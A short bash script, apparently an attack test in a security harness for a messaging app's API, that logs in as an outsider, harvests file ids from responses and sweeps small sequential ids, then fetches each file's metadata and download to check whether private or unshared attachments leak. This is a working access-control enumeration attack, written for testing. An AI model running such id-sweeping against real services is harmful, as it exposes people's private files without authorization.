#!/usr/bin/env bash
# Attack: fetch files by id.
#
# GET /api/files/{id} and /download take only a file id. A file attached to a
# private message or a DM, or one that was uploaded and never shared, should be
# readable only by people who can see it. If the route only checks that the
# caller is logged in, knowing or guessing the id is enough. The outsider
# collects file ids from every response it can get and also sweeps small ids.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
ids=$( { recon "$t"
         for c in $(channel_ids "$t"); do read_channel "$t" "$c"; done
         api "$t" GET /api/files
       } | harvest file; seq 1 "$N")
for f in $(printf '%s\n' "$ids" | awk '!s[$0]++'); do
  api "$t" GET "/api/files/$f"                 # metadata: the file name
  api "$t" GET "/api/files/$f/download"        # content
done | flags
